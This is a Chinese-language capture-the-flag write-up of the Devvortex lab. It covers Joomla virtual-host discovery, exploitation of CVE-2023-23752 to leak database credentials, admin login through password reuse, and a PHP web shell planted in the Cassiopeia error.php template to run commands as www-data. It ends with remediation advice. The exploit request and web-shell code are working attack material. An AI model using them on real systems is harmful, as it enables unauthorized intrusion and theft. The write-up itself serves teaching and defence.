# Devvortex — Writeup

## 攻击目标

本题从公开网站开始，逐步分析 HTTP 虚拟主机、Joomla 版本、Web Services 接口和后台管理功能，最终取得 PHP-FPM 的 Web 服务账户执行上下文并读取 Flag。

完整攻击路径：

1. 通过 HTTP Host 请求头枚举发现隐藏的 Joomla 虚拟主机；
2. 从公开版本清单确认 Joomla 4.2.6；
3. 利用 CVE-2023-23752 对 Web Services 端点的访问控制缺陷，读取应用配置；
4. 发现数据库账户与 Joomla Super User 账户复用了同一组凭据；
5. 登录 Joomla 管理后台，使用 Cassiopeia 模板编辑功能修改 PHP 文件；
6. 通过 HTTP 请求触发 PHP-FPM 执行代码，以 `www-data` 身份读取 Flag。

## 1. 侦察公开网站与 HTTP 服务

先检查目标开放的 Web 服务：

~~~bash
$ nmap -sC -sV -p80 <TARGET>
~~~

将公开站点映射到目标 IP：

~~~text
<TARGET_IP> devvortex.test
~~~

浏览器和命令行客户端会先把主机名解析为 IP 地址。hosts 文件只解决这个名称解析问题；它不会决定 Nginx 最终返回哪个网站。

同一 IP 和 TCP 端口可以承载多个 HTTP 虚拟主机。客户端发送 HTTP 请求时，会在 `Host` 请求头中带上访问的主机名，Web 服务器再根据该值选择对应的站点配置。因此，虚拟主机枚举和 DNS 子域名枚举不是一回事：这里要测试的是同一个目标 IP 对不同 HTTP Host 值的响应。

使用公开网站作为请求入口，枚举可能的主机名：

~~~bash
$ ffuf -ac -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u http://devvortex.test/ -H 'Host: FUZZ.devvortex.test'
~~~

`-u` 指定固定的目标 URL，`-H` 则让 ffuf 在每次请求中替换 Host 请求头里的 `FUZZ`。当某个值匹配到另一个虚拟主机时，响应内容、长度或状态通常会与默认站点不同；`-ac` 可以帮助过滤统一的默认响应。

发现候选主机名后，使用目标 IP 和显式 Host 请求头确认：

~~~bash
$ curl -i -H 'Host: dev.devvortex.test' http://<TARGET>/
~~~

响应来自 Joomla 站点，而不是公开的企业展示页面。这说明两个站点共用 HTTP 服务，但由不同的虚拟主机配置提供内容。

如果使用浏览器直接访问新发现的主机名，需要在 hosts 文件中补充该名称；如果使用 curl、Burp 或其他代理直接连接目标 IP，则可以继续通过 Host 请求头选择站点，不必提前添加该名称。

## 2. 识别 Joomla 及其版本

识别出 Joomla 后，先查看应用公开的版本清单：

~~~bash
$ curl -sS -H 'Host: dev.devvortex.test' http://<TARGET>/administrator/manifests/files/joomla.xml
~~~

响应中的版本字段为：

~~~xml
<version>4.2.6</version>
~~~

这里应以实际公开的版本元数据为依据，而不是根据页面外观或文件名推测版本。

Joomla 官方安全公告将 4.0.0 至 4.2.7 列为 CVE-2023-23752 的受影响版本，4.2.8 修复了该问题。因此，当前识别出的 4.2.6 落在受影响范围内。

参考：[Joomla 官方安全公告 — CVE-2023-23752](https://developer.joomla.org/security-centre/894-20230201-core-improper-access-check-in-webservice-endpoints.html)。

## 3. 理解 Web Services API 的响应格式

Joomla 4 提供 Web Services API。该 API 使用 JSON:API 格式，因此客户端应通过 HTTP `Accept` 请求头声明对应的媒体类型：

```http
Accept: application/vnd.api+json
```

`Accept` 是 HTTP 内容协商机制的一部分，表示客户端希望接收什么格式的响应。它本身不是绕过认证的参数，也不是 CVE 的触发条件。若请求没有声明 API 所需的媒体类型，服务端可能不会返回预期的 JSON:API 响应。

检查应用配置接口：

~~~bash
$ curl -sS -H 'Host: dev.devvortex.test' -H 'Accept: application/vnd.api+json' 'http://<TARGET>/api/index.php/v1/config/application?public=true' | jq '.data[]?.attributes | {user, password, db, host}'
~~~

响应中包含应用配置的数据库连接字段：

~~~json
{
  "user": "lewis",
  "password": "P4ntherg0t1n5r3c0n##",
  "db": "joomla",
  "host": "localhost"
}
~~~

需要区分两个概念：

- `Accept: application/vnd.api+json` 负责声明响应媒体类型；
- `public=true` 是该接口请求中的查询参数。

真正的问题是受影响版本的 Joomla Web Services 端点没有正确执行访问控制检查，未认证请求因此能够读取本应受到保护的配置数据。不能把这个问题简化成“只要在任意 Joomla API 后面加上 `public=true` 就能读取配置”。

CVE-2023-23752 属于 Web Services 端点访问控制不正确。这里的匿名请求越过了本应阻止未认证用户读取敏感配置的边界，泄露内容包括数据库连接用户名和密码。

## 4. 从配置泄露到 Joomla 管理员登录

上一步获得的数据库连接用户名为 `lewis`，密码为：

~~~text
P4ntherg0t1n5r3c0n##
~~~

数据库账户与 Joomla 用户账户本来是两个不同的身份。泄露数据库凭据并不意味着它们必然能够登录 CMS；本靶机之所以可以继续利用，是因为初始化数据中，数据库账户 `lewis` 与 Joomla Super User 账户复用了同一组密码。

访问 Joomla 管理入口：

~~~text
http://dev.devvortex.test/administrator/
~~~

使用以下凭据登录：

~~~text
Username: lewis
Password: P4ntherg0t1n5r3c0n##
~~~

这一步体现了凭据复用的风险：原本只用于应用连接数据库的密码，一旦通过配置泄露暴露给未认证用户，就可能进一步变成后台登录凭据。

## 5. 分析模板编辑功能与 PHP 执行边界

成功登录后，进入 Joomla 的站点模板管理界面：

1. 打开 System 中的 Site Templates；
2. 选择站点模板 Cassiopeia；
3. 打开模板文件列表；
4. 找到并编辑 `error.php`。

Cassiopeia 是 Joomla 站点使用的前端模板。模板目录中的 `error.php` 是实际的 PHP 文件，而不是普通的静态 HTML 页面。当前 Nginx 配置将 Joomla 站点的 PHP 请求转发给 PHP-FPM，因此，对该文件发起 HTTP 请求时，PHP-FPM 会解释并执行文件中的 PHP 代码。

管理员能够通过模板编辑器保存 PHP 文件，是 Joomla 后台提供的管理能力。它不是一个匿名用户可以直接利用的模板编辑器漏洞。攻击者必须先取得具有相应权限的后台账户，才能利用这项功能。

在 `error.php` 原有 Joomla 代码之前加入以下靶场验证代码：

~~~php
<?php
if (isset($_GET['cmd'])) {
    header('Content-Type: text/plain');
    echo shell_exec($_GET['cmd']);
    exit;
}
?>
~~~

不要删除原有模板代码。尤其要保留 Joomla 的初始化检查，例如：

~~~php
defined('_JEXEC') or die;
~~~

保存后，请求该 PHP 文件并验证执行身份：

~~~bash
$ curl -sS -H 'Host: dev.devvortex.test' 'http://<TARGET>/templates/cassiopeia/error.php?cmd=id%20-un'
www-data
~~~

返回结果为 `www-data`，说明 PHP 代码确实由 Web 服务执行，且当前执行账户是 `www-data`。

这里的权限边界来自 PHP-FPM 进程的运行身份。PHP 代码不会因为 Joomla 管理员登录就自动变成 root；它仍然受 PHP-FPM 进程账户的系统权限约束。

## 6. 读取 Web Flag

确认执行身份后，通过同一个 PHP 文件读取 Web 服务账户目录中的 Flag：

~~~bash
$ curl -sS -H 'Host: dev.devvortex.test' 'http://<TARGET>/templates/cassiopeia/error.php?cmd=cat%20/home/www-data/user.txt'
TTP{...}
~~~

提交目标实际返回的完整 Flag。

## 漏洞根因与修复

### Joomla Web Services 访问控制缺陷

CVE-2023-23752 的根因是受影响版本的 Web Services 端点没有正确限制未认证请求访问受保护的数据。应升级到修复版本，并进一步迁移到仍受支持的 Joomla 版本。升级后还应验证匿名用户不能通过 API 读取数据库密码、密钥或其他敏感配置。

### 数据库与 CMS 管理账户凭据复用

数据库连接账户与 CMS 管理账户应使用不同的密码。数据库密码泄露不应直接转化为后台管理员登录权限。应为不同服务和身份配置独立凭据，并限制数据库账户只拥有应用运行所需的数据库权限。

### 管理后台模板编辑权限

模板编辑器属于高权限管理功能。应限制能够修改 PHP 模板文件的管理员数量，保护后台入口，启用多因素认证，并对模板文件变更进行审计。若生产环境不需要在线编辑模板，应考虑禁用相关编辑功能。

### PHP-FPM 运行权限

PHP 文件最终以 PHP-FPM 进程的系统账户执行。应遵循最小权限原则，避免 Web 服务账户读取无关用户目录、备份文件、密钥和系统配置。应用文件与可写数据目录也应分离，避免 Web 服务账户拥有不必要的代码修改权限。

